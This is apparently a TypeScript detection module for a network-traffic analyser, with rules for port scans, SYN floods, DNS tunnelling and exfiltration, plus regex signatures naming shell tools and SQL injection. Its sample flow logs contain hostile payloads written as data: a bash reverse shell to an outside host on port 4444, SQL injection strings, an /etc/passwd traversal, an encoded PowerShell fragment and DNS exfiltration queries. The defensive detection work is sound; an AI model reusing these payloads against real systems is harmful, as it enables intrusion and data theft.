import type {
  FlowLogRecord,
  IncidentRecord,
  IncidentSeverity,
  Severity,
  SourceType,
} from '../types/security';

export interface RawFlowInput {
  timestamp: string;
  srcIp: string;
  srcPort: number;
  dstIp: string;
  dstPort: number;
  protocol: string;
  bytes: number;
  packets: number;
  flags: string;
  payloadSnippet: string;
}

const KNOWN_MALICIOUS_IPS = new Set([
  '185.220.101.47',
  '45.155.205.233',
  '91.240.118.172',
  '194.26.135.84',
  '103.145.13.99',
  '5.188.206.14',
]);

const HIGH_RISK_PORTS: Record<number, { label: string; severity: IncidentSeverity; rule: string }> = {
  21: { label: 'Cleartext FTP Service Probe', severity: 'medium', rule: 'PORT_21_FTP' },
  23: { label: 'Unencrypted Telnet Access', severity: 'high', rule: 'PORT_23_TELNET' },
  445: { label: 'SMB Lateral Movement Probe', severity: 'high', rule: 'PORT_445_SMB' },
  3389: { label: 'RDP Brute-Force / Exposure', severity: 'medium', rule: 'PORT_3389_RDP' },
  4444: { label: 'Metasploit Default Handler Port', severity: 'critical', rule: 'PORT_4444_C2' },
  6667: { label: 'IRC C2 Channel Traffic', severity: 'high', rule: 'PORT_6667_IRC' },
  9050: { label: 'Tor SOCKS Proxy Tunnel', severity: 'high', rule: 'PORT_9050_TOR' },
};

const PAYLOAD_SIGNATURES: Array<{
  pattern: RegExp;
  threatType: string;
  ruleMatched: string;
  severity: IncidentSeverity;
}> = [
  {
    pattern: /(\bUNION\s+SELECT\b|'\s*OR\s*'1'\s*=\s*'1|xp_cmdshell|INFORMATION_SCHEMA)/i,
    threatType: 'SQL Injection Payload',
    ruleMatched: 'SIG_SQLI_INJECTION',
    severity: 'critical',
  },
  {
    pattern: /(\/bin\/sh|bash\s+-i|nc\s+-e|curl\s+.*\|\s*sh|powershell\s+-enc|wget\s+http)/i,
    threatType: 'Remote Command Execution',
    ruleMatched: 'SIG_RCE_SHELL',
    severity: 'critical',
  },
  {
    pattern: /(\.\.\/\.\.\/etc\/passwd|\.\.\\\.\.\\windows|<script\b|eval\s*\()/i,
    threatType: 'Path Traversal / XSS Probe',
    ruleMatched: 'SIG_TRAVERSAL_XSS',
    severity: 'high',
  },
  {
    pattern: /(Authorization:\s*Basic\s+|USER\s+root|PASS\s+[a-zA-Z0-9!@#$%^&*]{3,}|SELECT\s+\*\s+FROM)/i,
    threatType: 'Cleartext Credential Exposure',
    ruleMatched: 'SIG_CLEARTEXT_AUTH',
    severity: 'medium',
  },
];

function clampStr(val: unknown, maxLen: number, fallback = ''): string {
  const s = typeof val === 'string' ? val.trim() : String(val ?? fallback).trim();
  return s.slice(0, maxLen);
}

function clampInt(val: unknown, min: number, max: number, fallback = 0): number {
  const n = typeof val === 'number' ? val : Number.parseInt(String(val ?? ''), 10);
  if (Number.isNaN(n)) return fallback;
  return Math.max(min, Math.min(max, Math.trunc(n)));
}

function parseCsvLine(line: string): string[] {
  const result: string[] = [];
  let current = '';
  let inQuotes = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (ch === '"') {
      if (inQuotes && line[i + 1] === '"') {
        current += '"';
        i++;
      } else {
        inQuotes = !inQuotes;
      }
    } else if (ch === ',' && !inQuotes) {
      result.push(current.trim());
      current = '';
    } else {
      current += ch;
    }
  }
  result.push(current.trim());
  return result;
}

export function detectSourceFormat(rawText: string): SourceType {
  const trimmed = rawText.trim();
  if (trimmed.startsWith('[') || trimmed.startsWith('{')) return 'pcap_json';
  if (trimmed.includes('\t') && !trimmed.includes(',')) return 'zeek_tsv';
  return 'csv';
}

export function parseFlowInput(rawText: string): {
  flows: RawFlowInput[];
  detectedFormat: SourceType;
  parseWarnings: string[];
} {
  const trimmed = rawText.trim();
  if (!trimmed) {
    return { flows: [], detectedFormat: 'csv', parseWarnings: ['Input is empty.'] };
  }

  const warnings: string[] = [];
  const format = detectSourceFormat(trimmed);

  if (format === 'pcap_json') {
    try {
      const parsed = JSON.parse(trimmed);
      const list = Array.isArray(parsed) ? parsed : Array.isArray(parsed.flows) ? parsed.flows : [parsed];
      const flows: RawFlowInput[] = list.slice(0, 500).map((item: Record<string, unknown>, idx: number) => ({
        timestamp: clampStr(item.timestamp ?? item.ts ?? item.time ?? new Date().toISOString(), 64),
        srcIp: clampStr(item.srcIp ?? item.src_ip ?? item['id.orig_h'] ?? item.source_ip ?? `10.0.0.${(idx % 20) + 1}`, 64),
        srcPort: clampInt(item.srcPort ?? item.src_port ?? item['id.orig_p'], 0, 65535, 0),
        dstIp: clampStr(item.dstIp ?? item.dst_ip ?? item['id.resp_h'] ?? item.dest_ip ?? '10.0.1.10', 64),
        dstPort: clampInt(item.dstPort ?? item.dst_port ?? item['id.resp_p'], 0, 65535, 0),
        protocol: clampStr(item.protocol ?? item.proto ?? 'TCP', 24).toUpperCase(),
        bytes: clampInt(item.bytes ?? item.orig_bytes ?? item.length, 0, 1000000000, 0),
        packets: clampInt(item.packets ?? item.orig_pkts ?? 1, 0, 10000000, 1),
        flags: clampStr(item.flags ?? item.tcp_flags ?? item.conn_state ?? '', 32),
        payloadSnippet: clampStr(item.payloadSnippet ?? item.payload ?? item.info ?? '', 512),
      }));
      return { flows, detectedFormat: 'pcap_json', parseWarnings: warnings };
    } catch {
      warnings.push('Invalid JSON structure; falling back to line-based parser.');
    }
  }

  const lines = trimmed
    .split(/\r?\n/)
    .map((l) => l.trim())
    .filter((l) => l.length > 0 && !l.startsWith('#separator') && !l.startsWith('#set_separator') && !l.startsWith('#empty_field') && !l.startsWith('#unset_field') && !l.startsWith('#path') && !l.startsWith('#open'));

  if (lines.length === 0) {
    return { flows: [], detectedFormat: format, parseWarnings: ['No log lines found.'] };
  }

  const delimiter = format === 'zeek_tsv' ? '\t' : ',';
  const splitRow = (line: string) =>
    delimiter === '\t' ? line.split('\t').map((s) => s.trim()) : parseCsvLine(line);

  let headerLine = lines[0];
  let startIdx = 0;
  if (headerLine.startsWith('#fields')) {
    headerLine = headerLine.replace(/^#fields\s*/, '');
    startIdx = 1;
  }

  const firstTokens = splitRow(headerLine).map((h) => h.toLowerCase());
  const looksLikeHeader = firstTokens.some((t) =>
    ['src_ip', 'srcip', 'id.orig_h', 'dst_ip', 'dstip', 'protocol', 'proto', 'timestamp', 'ts'].includes(t),
  );

  let colMap = {
    timestamp: 0,
    srcIp: 1,
    srcPort: 2,
    dstIp: 3,
    dstPort: 4,
    protocol: 5,
    bytes: 6,
    packets: 7,
    flags: 8,
    payload: 9,
  };

  if (looksLikeHeader) {
    startIdx = 1;
    const findCol = (aliases: string[]) => firstTokens.findIndex((h) => aliases.includes(h));
    colMap = {
      timestamp: findCol(['timestamp', 'ts', 'time', 'date', 'datetime']),
      srcIp: findCol(['src_ip', 'srcip', 'source_ip', 'id.orig_h', 'src']),
      srcPort: findCol(['src_port', 'srcport', 'source_port', 'id.orig_p', 'sport']),
      dstIp: findCol(['dst_ip', 'dstip', 'dest_ip', 'destination_ip', 'id.resp_h', 'dst']),
      dstPort: findCol(['dst_port', 'dstport', 'dest_port', 'destination_port', 'id.resp_p', 'dport']),
      protocol: findCol(['protocol', 'proto', 'l4_proto']),
      bytes: findCol(['bytes', 'orig_bytes', 'byte_count', 'size', 'length']),
      packets: findCol(['packets', 'orig_pkts', 'pkt_count', 'pkts']),
      flags: findCol(['flags', 'tcp_flags', 'conn_state']),
      payload: findCol(['payload', 'payload_snippet', 'info', 'uri', 'query', 'message']),
    };
  }

  const flows: RawFlowInput[] = [];
  for (let i = startIdx; i < Math.min(lines.length, startIdx + 500); i++) {
    if (lines[i].startsWith('#')) continue;
    const cells = splitRow(lines[i]);
    if (cells.length < 4) {
      warnings.push(`Skipped malformed line ${i + 1} (fewer than 4 columns).`);
      continue;
    }
    const getCell = (idx: number, fallbackIdx: number) =>
      idx >= 0 ? (cells[idx] ?? '') : (cells[fallbackIdx] ?? '');

    flows.push({
      timestamp: clampStr(getCell(colMap.timestamp, 0) || new Date().toISOString(), 64),
      srcIp: clampStr(getCell(colMap.srcIp, 1) || '0.0.0.0', 64),
      srcPort: clampInt(getCell(colMap.srcPort, 2), 0, 65535, 0),
      dstIp: clampStr(getCell(colMap.dstIp, 3) || '0.0.0.0', 64),
      dstPort: clampInt(getCell(colMap.dstPort, 4), 0, 65535, 0),
      protocol: clampStr(getCell(colMap.protocol, 5) || 'TCP', 24).toUpperCase(),
      bytes: clampInt(getCell(colMap.bytes, 6), 0, 1000000000, 0),
      packets: clampInt(getCell(colMap.packets, 7), 0, 10000000, 1),
      flags: clampStr(getCell(colMap.flags, 8), 32),
      payloadSnippet: clampStr(getCell(colMap.payload, 9), 512),
    });
  }

  return { flows, detectedFormat: format, parseWarnings: warnings };
}

function severityRank(sev: Severity): number {
  switch (sev) {
    case 'critical':
      return 4;
    case 'high':
      return 3;
    case 'medium':
      return 2;
    case 'low':
      return 1;
    default:
      return 0;
  }
}

export function analyzeFlows(
  rawFlows: RawFlowInput[],
  ownerId: string,
  workspaceId: string,
): {
  analyzedFlows: FlowLogRecord[];
  incidents: IncidentRecord[];
  stats: {
    totalFlows: number;
    suspiciousCount: number;
    criticalCount: number;
    totalBytes: number;
  };
} {
  // Pass 1: Compute per-source-IP fan-out for port scan & SYN flood correlation
  const srcDistinctDstPorts = new Map<string, Set<number>>();
  const srcSynOnlyCounts = new Map<string, number>();

  for (const flow of rawFlows) {
    if (!srcDistinctDstPorts.has(flow.srcIp)) {
      srcDistinctDstPorts.set(flow.srcIp, new Set());
    }
    if (flow.dstPort > 0) {
      srcDistinctDstPorts.get(flow.srcIp)!.add(flow.dstPort);
    }
    if (flow.flags.toUpperCase() === 'SYN' || flow.flags.toUpperCase() === 'S0') {
      srcSynOnlyCounts.set(flow.srcIp, (srcSynOnlyCounts.get(flow.srcIp) ?? 0) + 1);
    }
  }

  // Pass 2: Evaluate detection rules per flow
  const analyzedFlows: FlowLogRecord[] = rawFlows.map((flow, index) => {
    let severity: Severity = 'normal';
    let threatType = 'Normal Traffic';
    let ruleMatched = 'NONE';

    const updateIfHigher = (candSev: Severity, candThreat: string, candRule: string) => {
      if (severityRank(candSev) > severityRank(severity)) {
        severity = candSev;
        threatType = candThreat;
        ruleMatched = candRule;
      }
    };

    // 1. Known malicious IP check
    if (KNOWN_MALICIOUS_IPS.has(flow.srcIp) || KNOWN_MALICIOUS_IPS.has(flow.dstIp)) {
      updateIfHigher('high', 'Threat-Intel Flagged IP', 'TI_KNOWN_MALICIOUS_IP');
    }

    // 2. Port Scan fan-out (>= 4 distinct destination ports in capture)
    const distinctPorts = srcDistinctDstPorts.get(flow.srcIp)?.size ?? 0;
    if (distinctPorts >= 4 && (flow.flags.toUpperCase().includes('SYN') || flow.flags === 'S0')) {
      updateIfHigher('high', 'Port Scan / Reconnaissance', 'BEHAV_PORT_SCAN_FANOUT');
    }

    // 3. SYN Flood burst (>= 5 SYN-only flows)
    if ((srcSynOnlyCounts.get(flow.srcIp) ?? 0) >= 5) {
      updateIfHigher('high', 'SYN Flood / Half-Open Burst', 'BEHAV_SYN_FLOOD');
    }

    // 4. High-risk port / protocol
    const portSig = HIGH_RISK_PORTS[flow.dstPort];
    if (portSig) {
      updateIfHigher(portSig.severity, portSig.label, portSig.rule);
    }

    // 5. DNS tunneling / oversized TXT anomaly
    if (flow.dstPort === 53 && (flow.bytes > 512 || flow.payloadSnippet.length > 90)) {
      updateIfHigher('high', 'Suspected DNS Tunneling', 'PROTO_DNS_EXFIL_SIZE');
    }

    // 6. High-volume outbound exfiltration on non-standard port
    const isCommonWebPort = flow.dstPort === 80 || flow.dstPort === 443;
    if (flow.bytes >= 450000 && !isCommonWebPort) {
      updateIfHigher('high', 'High-Volume Data Exfiltration', 'VOL_OUTBOUND_EXFIL');
    }

    // 7. ICMP tunnel / flood check
    if (flow.protocol === 'ICMP' && flow.bytes > 1024) {
      updateIfHigher('medium', 'Oversized ICMP Payload', 'PROTO_ICMP_COVERT');
    }

    // 8. DPI payload signature matching
    for (const sig of PAYLOAD_SIGNATURES) {
      if (sig.pattern.test(flow.payloadSnippet)) {
        updateIfHigher(sig.severity, sig.threatType, sig.ruleMatched);
      }
    }

    return {
      id: `flow_${String(index + 1).padStart(4, '0')}`,
      ownerId,
      workspaceId,
      timestamp: flow.timestamp,
      srcIp: flow.srcIp,
      srcPort: flow.srcPort,
      dstIp: flow.dstIp,
      dstPort: flow.dstPort,
      protocol: flow.protocol,
      bytes: flow.bytes,
      packets: flow.packets,
      flags: flow.flags,
      payloadSnippet: flow.payloadSnippet,
      severity,
      threatType,
      ruleMatched,
    };
  });

  // Pass 3: Aggregate suspicious flows into SQL-style Incident Summaries
  const incidentBuckets = new Map<
    string,
    {
      srcIp: string;
      threatCategory: string;
      severity: IncidentSeverity;
      flowCount: number;
      totalBytes: number;
      targetPorts: Set<number>;
      firstSeen: string;
      lastSeen: string;
      rules: Set<string>;
    }
  >();

  let suspiciousCount = 0;
  let criticalCount = 0;
  let totalBytes = 0;

  for (const flow of analyzedFlows) {
    totalBytes += flow.bytes;
    if (flow.severity === 'normal') continue;

    suspiciousCount++;
    if (flow.severity === 'critical') criticalCount++;

    const key = `${flow.srcIp}::${flow.threatType}`;
    const existing = incidentBuckets.get(key);
    const sev = flow.severity as IncidentSeverity;

    if (!existing) {
      incidentBuckets.set(key, {
        srcIp: flow.srcIp,
        threatCategory: flow.threatType,
        severity: sev,
        flowCount: 1,
        totalBytes: flow.bytes,
        targetPorts: new Set(flow.dstPort > 0 ? [flow.dstPort] : []),
        firstSeen: flow.timestamp,
        lastSeen: flow.timestamp,
        rules: new Set([flow.ruleMatched]),
      });
    } else {
      existing.flowCount += 1;
      existing.totalBytes += flow.bytes;
      if (flow.dstPort > 0 && existing.targetPorts.size < 16) {
        existing.targetPorts.add(flow.dstPort);
      }
      if (severityRank(sev) > severityRank(existing.severity)) {
        existing.severity = sev;
      }
      if (flow.timestamp < existing.firstSeen) existing.firstSeen = flow.timestamp;
      if (flow.timestamp > existing.lastSeen) existing.lastSeen = flow.timestamp;
      existing.rules.add(flow.ruleMatched);
    }
  }

  const incidents: IncidentRecord[] = Array.from(incidentBuckets.values())
    .sort((a, b) => severityRank(b.severity) - severityRank(a.severity) || b.flowCount - a.flowCount)
    .map((bucket, idx) => {
      const ports = Array.from(bucket.targetPorts).slice(0, 16);
      const ruleList = Array.from(bucket.rules).join(', ');
      return {
        id: `inc_${String(idx + 1).padStart(3, '0')}`,
        ownerId,
        workspaceId,
        srcIp: bucket.srcIp,
        threatCategory: bucket.threatCategory,
        severity: bucket.severity,
        flowCount: bucket.flowCount,
        totalBytes: bucket.totalBytes,
        targetPorts: ports,
        firstSeen: bucket.firstSeen,
        lastSeen: bucket.lastSeen,
        status: 'open',
        summary: clampStr(
          `Detected ${bucket.flowCount} suspicious flow(s) from ${bucket.srcIp} targeting port(s) ${ports.join(', ') || 'N/A'} (${ruleList}).`,
          500,
        ),
      };
    });

  return {
    analyzedFlows,
    incidents,
    stats: {
      totalFlows: analyzedFlows.length,
      suspiciousCount,
      criticalCount,
      totalBytes,
    },
  };
}

export interface SampleDataset {
  id: string;
  name: string;
  description: string;
  csv: string;
}

export const SAMPLE_DATASETS: SampleDataset[] = [
  {
    id: 'enterprise-perimeter',
    name: 'Perimeter Firewall & App Gateway Capture',
    description: 'Mixed enterprise ingress/egress CSV flows with SQLi, port scanning, SMB lateral probes, DNS tunneling, and normal HTTPS baseline.',
    csv: `timestamp,src_ip,src_port,dst_ip,dst_port,protocol,bytes,packets,flags,payload
2026-12-16T02:10:01Z,10.24.4.18,54112,10.24.10.5,443,TCP,4280,14,ACK,TLSv1.3 Application Data
2026-12-16T02:10:04Z,185.220.101.47,49821,10.24.10.20,22,TCP,1280,18,SYN,SSH-2.0-OpenSSH_probe
2026-12-16T02:10:05Z,185.220.101.47,49822,10.24.10.20,23,TCP,640,8,SYN,Telnet handshake attempt
2026-12-16T02:10:06Z,185.220.101.47,49823,10.24.10.20,445,TCP,1920,22,SYN,SMB Negotiate Protocol Request
2026-12-16T02:10:07Z,185.220.101.47,49824,10.24.10.20,3389,TCP,1540,16,SYN,RDP Cookie mstshash=admin
2026-12-16T02:10:09Z,185.220.101.47,49825,10.24.10.20,8080,TCP,890,10,SYN,GET /admin HTTP/1.1
2026-12-16T02:11:12Z,10.24.4.25,51004,10.24.10.5,443,TCP,18420,32,ACK,TLSv1.3 Session Ticket
2026-12-16T02:11:45Z,45.155.205.233,38910,10.24.10.12,80,TCP,2480,12,PSH-ACK,"GET /api/users?id=1 UNION SELECT username,password FROM accounts HTTP/1.1"
2026-12-16T02:11:48Z,45.155.205.233,38914,10.24.10.12,80,TCP,1920,10,PSH-ACK,"POST /login HTTP/1.1 body: user=' OR '1'='1"
2026-12-16T02:12:03Z,10.24.8.44,61204,172.16.40.9,53,UDP,1420,9,NONE,"TXT 4a6f686e446f655f657866696c5f6368756e6b5f30315f7365637265745f646174615f7061796c6f61642e63322e6578616d706c65.c2tunnel.net"
2026-12-16T02:12:15Z,10.24.8.44,61209,172.16.40.9,53,UDP,1380,8,NONE,"TXT 7061796c6f61645f6368756e6b5f30325f61646d696e5f6b6579735f76325f656e637279707465642e63322e6578616d706c65.c2tunnel.net"
2026-12-16T02:13:02Z,194.26.135.84,44102,10.24.10.15,8080,TCP,3120,15,PSH-ACK,"POST /upload HTTP/1.1 cmd=bash -i >& /dev/tcp/194.26.135.84/4444 0>&1"
2026-12-16T02:13:09Z,10.24.10.15,52100,194.26.135.84,4444,TCP,684000,512,PSH-ACK,Outbound reverse shell binary stream
2026-12-16T02:14:22Z,10.24.4.31,55820,10.24.10.5,443,TCP,9640,19,ACK,TLSv1.3 Application Data
2026-12-16T02:14:55Z,91.240.118.172,51992,10.24.10.12,80,TCP,1640,9,PSH-ACK,"GET /static/../../etc/passwd HTTP/1.1"
2026-12-16T02:15:10Z,10.24.5.12,48900,10.24.10.8,21,TCP,840,7,PSH-ACK,"USER root PASS winter2026!"
2026-12-16T02:15:40Z,10.24.4.18,54199,8.8.8.8,53,UDP,142,2,NONE,A api.internal.example.com
2026-12-16T02:16:05Z,10.24.6.90,50412,10.24.10.5,443,TCP,12450,24,ACK,TLSv1.3 Application Data`,
  },
  {
    id: 'lateral-ransomware-drill',
    name: 'East-West SMB & RCE Lateral Movement',
    description: 'Internal workstation compromised and probing SMB/RDP/Telnet across subnet 10.10.20.0/24 with encoded PowerShell payloads.',
    csv: `timestamp,src_ip,src_port,dst_ip,dst_port,protocol,bytes,packets,flags,payload
2026-12-16T03:01:10Z,10.10.5.77,58101,10.10.20.11,445,TCP,2400,18,SYN,SMB2 Session Setup Request
2026-12-16T03:01:12Z,10.10.5.77,58102,10.10.20.12,445,TCP,2400,18,SYN,SMB2 Tree Connect IPC$
2026-12-16T03:01:14Z,10.10.5.77,58103,10.10.20.14,3389,TCP,1820,14,SYN,RDP Negotiation Request
2026-12-16T03:01:16Z,10.10.5.77,58104,10.10.20.15,23,TCP,960,9,SYN,Telnet IAC DO ECHO
2026-12-16T03:01:19Z,10.10.5.77,58105,10.10.20.18,5985,TCP,4120,21,PSH-ACK,"POST /wsman powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
2026-12-16T03:02:01Z,10.10.5.77,58110,103.145.13.99,9050,TCP,920000,640,PSH-ACK,SOCKS5 Tor exit relay exfiltration
2026-12-16T03:02:30Z,10.10.5.14,49200,10.10.20.10,443,TCP,5420,15,ACK,TLSv1.3 Application Data
2026-12-16T03:03:00Z,10.10.5.19,49312,10.10.20.10,443,TCP,3180,11,ACK,TLSv1.3 Application Data`,
  },
];
